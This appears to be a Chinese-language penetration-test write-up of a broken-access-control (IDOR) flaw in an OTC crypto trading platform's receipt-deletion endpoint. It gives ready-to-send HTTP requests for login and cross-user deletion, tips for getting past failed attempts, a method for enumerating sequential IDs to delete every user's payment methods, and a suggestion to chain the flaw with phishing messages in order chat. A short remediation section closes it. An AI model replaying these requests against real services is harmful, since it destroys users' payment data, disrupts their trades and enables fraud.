# AEGET /otc/user/deleteReceipt 跨用户删除收款方式（Broken Access Control / IDOR）

## 0. 结论

`/otc` 命名空间只校验「有没有有效 JWT」，不校验「这条 receiptId 是不是你的」。
`POST /otc/user/deleteReceipt` 完全按请求体里的 `receiptId` 定位记录并直接删除：

- 任意登录用户 → 200 `{"code":0,"msg":"success","data":true}`
- 受害者 `GET /otc/user/getReceipt` 回读 → 被删记录真实消失
- `receiptId` 为 **4 位连续递增整数**（实测 1211–1221），可枚举批量删全站用户的收款方式
- 参数口径极窄：只认 `application/x-www-form-urlencoded` 的 `receiptId`，JSON / `id` 字段一律 `invalid_receiptId`

## 1. 前置条件

1. **任意一个有效会话 JWT**（不需要受害者凭据）。dev 登录链：
   ```http
   POST /uc/p/login/first HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   username=<手机号>&telCountryCode=86&password=<RSA 分段密文>
   → 200 {"code":-10022,"msg":"<uuid>#<手机号>_3","data":"86#<手机号>"}

   POST /uc/p/login/second HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   prefixAuth=<上一步 msg 整串>
   → 200 {"code":0,"data":{"token":"eyJhbGciOiJSUzI1NiJ9..."}}
   ```
   同产品免码注册/重置链见本库 `aeget-uc-p-register-verifycode-geetest-bypass`、
   `aeget-uc-p-reset-second-no-phonecode-any-account-takeover`。
2. **目标 receiptId**。无需泄露来源：同一个 `/otc` 面里 `GET /otc/order/getReceipt?id=<orderId>`
   会直接吐出他人订单的收款账户数组（含 `id` 字段），见本库
   `aeget-otc-order-receipt-statistic-idor-cross-user-rw`；也可以直接低位枚举。
3. 公共头（缺 `tenantId` 会路由到错误租户）：

```
Authorization: <JWT>
platform: web
version: 1.0.0
lang: en
tenantId: 3            # dev 部署为 3；生产按站点实际租户号
asi-uuid: <任意 uuid>
```

## 2. 复现步骤（双账号对照）

### 2.1 受害者基线：确认记录存在

```http
GET /otc/user/getReceipt HTTP/1.1
Host: <target>
Authorization: <VICTIM_JWT>
platform: web
version: 1.0.0
tenantId: 3
```

```json
{"code":0,"data":[
  {"id":1211,"type":2,"status":1},
  {"id":1212,"type":2,"status":1},
  {"id":1213,"type":2,"status":1},
  {"id":1214,"account":"<REDACTED_CARD>","depositBank":"<REDACTED_BANK>","status":1}
]}
```

记下 `1214` 作为删除目标。

### 2.2 攻击者越权删除（核心一发）

```http
POST /otc/user/deleteReceipt HTTP/1.1
Host: <target>
Authorization: <ATTACKER_JWT>
Content-Type: application/x-www-form-urlencoded
platform: web
version: 1.0.0
tenantId: 3

receiptId=1214
```

```json
{"code":0,"msg":"success","data":true}
```

注意：攻击者的账号与 `1214` 毫无关系，服务端没有任何归属校验。

### 2.3 受害者回读：删除真实生效

```http
GET /otc/user/getReceipt HTTP/1.1
Host: <target>
Authorization: <VICTIM_JWT>
tenantId: 3
```

```json
{"code":0,"data":[{"id":1211,...},{"id":1212,...},{"id":1213,...}]}
```

`1214` 已消失 → 跨用户删除成立（不是「接口假装成功」）。

### 2.4 阴性对照（必做）

```http
POST /otc/user/deleteReceipt HTTP/1.1
Authorization: <ATTACKER_JWT>
Content-Type: application/x-www-form-urlencoded

receiptId=999999999
```

```json
{"code":-1,"msg":"invalid_receiptId","data":null}
```

不存在的 id 明确报错，排除「参数被忽略、永远返回 code=0」的误报路径。

### 2.5 参数口径对照（解释为什么很多人打不出来）

同一攻击者对自己名下 1215：

| 请求 | 结果 |
|------|------|
| `POST /otc/user/updateReceiptStatus`，form `receiptId=1215` | `{"code":0,"data":true}`，status 1→0 |
| 同上，JSON `{"receiptId":1215}` | `invalid_receiptId` |
| 同上，form `id=1215` | `invalid_receiptId` |
| `POST /otc/user/deleteReceipt`，JSON `{"receiptId":1214}` | `invalid_receiptId` |

结论：`/otc/user/*Receipt` 这一族只做 form 表单绑定，字段名必须是 `receiptId`。

## 3. 批量枚举（授权范围内）

`receiptId` 是 4 位连续整数，实测 1211–1221 全为有效记录。攻击者侧不可见全部 id，
但可通过以下来源拿：

1. `GET /otc/order/getReceipt?id=<任意可见订单号>` → 返回数组里的 `id`（他人收款方式的主键）；
2. `/otc/user/statistic`、客服工单、订单聊天里的凭证图 URL 等配套泄露面；
3. 低位直接枚举 1200–1300（每发间隔 ≥1s，命中 `code=0` 记入结果，`invalid_receiptId` 跳过）。

落库/回滚建议：删除前先用受害者侧 `getReceipt` 全量保存 `id + type + account(脱敏)`，
便于恢复核对；生产环境不要无差别删除，按确认属于测试账号的 id 定向删除。

## 4. 判据速查

| 现象 | 判定 |
|------|------|
| 攻击者 token + 他人 receiptId → `code=0` | 无归属校验 |
| 受害者 token 回读该 id 消失 | 删除真实落库（不是软失败） |
| 不存在 id → `invalid_receiptId` | 接口确有按 id 查询逻辑，排除无条件成功 |
| JSON body / `id` 字段 → `invalid_receiptId` | 参数口径是 form `receiptId` |

## 5. 常见失败原因

- **`invalid_receiptId`**：用了 JSON body，或字段写成 `id` / `receiptId` 拼错。
- **401 / 未登录**：JWT 过期、漏 `Authorization`。
- **业务码非 0（1003 等）**：`tenantId` 与账号所属租户不一致；dev 部署为 `3`，
  生产从 `/pro/p/app/conf` 或登录响应里取。
- **删成功但受害者仍能看到**：前端/网关缓存，直接再发一次 `getReceipt` 复核。
- **全站 404**：Host 打到了前端 SPA，没有命中 `/otc` 后端；换承载 OTC 的入口域。

## 6. 影响与延伸

- **业务中断**：OTC 收款方式被删 → 卖家无法出币、买家付款无收款方，订单卡在进行态，
  放币/结算链路直接断；对特定目标定向打击可让其在窗口期无法完成交易。
- **批量破坏**：4 位递增 id + 无归属校验 = 全站收款方式可被逐个清空，
  不需要任何受害者凭据，也不需要知道对方手机号/uid。
- **配套链**：`GET /otc/order/getReceipt` 泄露的 `id` 天然是 deleteReceipt 的弹药；
  再用 `POST /otc/order/reply/createTxt` 在同一订单聊天里发「请重新绑定收款方式」的话术，
  可做成有说服力的钓鱼/诈骗闭环（详见本库 `aeget-otc-order-receipt-statistic-idor-cross-user-rw`）。
- **与已有条目的边界**：本条目只覆盖 `/otc/user/deleteReceipt` 这一条**写/删**路径及其参数口径、
  枚举与批量删除；同一命名空间下的订单读取、收款账户读取、用户统计、订单聊天写入见
  `aeget-otc-order-receipt-statistic-idor-cross-user-rw`（两条互补，不重复）。

## 7. 修复建议（给甲方）

`deleteReceipt` / `updateReceiptStatus` 必须在 service 层加 `receipt.userId == token.userId` 的归属校验，
校验失败返回统一业务错误码（不要区分「不存在」与「不是你的」，避免成为 id 存在性 oracle）；
`receiptId` 改为不可枚举的雪花/UUID 主键；删除操作加二次确认（资金密码或 TOTP），并记录审计日志
（操作人 userId、目标 receiptId、来源 IP），便于事后批量删除的行为检测与回滚。
